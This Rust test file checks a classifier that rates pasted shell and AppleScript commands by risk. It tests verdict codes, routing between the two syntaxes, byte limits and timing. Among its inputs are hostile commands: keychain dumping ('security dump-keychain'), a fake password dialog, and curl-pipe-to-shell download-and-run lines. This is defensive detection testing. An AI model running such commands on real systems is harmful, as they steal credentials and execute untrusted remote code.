use std::time::Instant;
use yopo_rs::{LIMIT, check, check_applescript, monitor_classify};

#[test]
fn matches_manual_shell_corpus() {
    for row in include_str!("../../../fixtures/command-check/cases.tsv")
        .lines()
        .filter(|r| !r.starts_with('#'))
    {
        let mut fields = row.splitn(4, '|');
        let reason = fields.nth(2).unwrap();
        let input = fields
            .next()
            .unwrap()
            .replace("\\n", "\n")
            .replace("\\u200b", "\u{200b}");
        let manual = check(&input).render();
        let expected = match (manual.lines().next().unwrap(), reason) {
            ("Suspicious", _) => 1,
            ("High risk", "download-run-insecure" | "download-run-obfuscated") => 3,
            ("High risk", _) => 2,
            ("Inconclusive" | "Not analyzed" | "No warning signs found", _) => 0,
            _ => panic!("unexpected verdict"),
        };
        assert_eq!(monitor_classify(input.as_bytes()), expected, "{reason}");
    }
}

#[test]
fn route_once_by_outer_syntax() {
    for (input, expected) in [
        ("do shell script \"echo hello\"", 4),
        (
            "-- sample\nset cmd to \"security dump-keychain\"\ndo shell script cmd",
            5,
        ),
        (
            "display dialog \"example\" default answer \"\" with hidden answer",
            4,
        ),
        ("osascript -e 'do shell script \"echo hello\"'", 1),
        (
            "/usr/bin/osascript -e 'do shell script \"security dump-keychain\"'",
            2,
        ),
        ("curl -k https://get.invalid\nsecurity dump-keychain", 2),
        ("echo $HOME\npbpaste", 1),
    ] {
        let manual = if expected >= 4 {
            check_applescript(input)
        } else {
            check(input)
        };
        assert_eq!(
            manual.code(),
            if matches!(expected, 1 | 4) { 10 } else { 11 }
        );
        assert_eq!(monitor_classify(input.as_bytes()), expected);
    }
}

#[test]
fn silent_and_byte_limits() {
    for input in [
        "",
        "\t",
        "Hello\u{200b} world",
        "https://get.invalid",
        "pbpaste\0",
        "echo $HOME",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0);
    }
    assert_eq!(monitor_classify(b"pbpaste\xff"), 0);
    let mut input = "pbpaste #é".to_owned();
    input.push_str(&" ".repeat(LIMIT - input.len()));
    assert_eq!(monitor_classify(input.as_bytes()), 1);
    input.push(' ');
    assert_eq!(monitor_classify(input.as_bytes()), 0);
}

#[test]
fn time_synthetic_classifications() {
    let mut samples = Vec::new();
    for i in 0..100 {
        let mut input = format!("curl http://get.invalid/{i} | sh #");
        input.push_str(&"x".repeat(4096 - input.len()));
        let start = Instant::now();
        assert_eq!(monitor_classify(input.as_bytes()), 3);
        samples.push(start.elapsed());
    }
    samples.sort_unstable();
    eprintln!(
        "100 offline classifications, 4 KiB each, p95 {:?}",
        samples[94]
    );
}
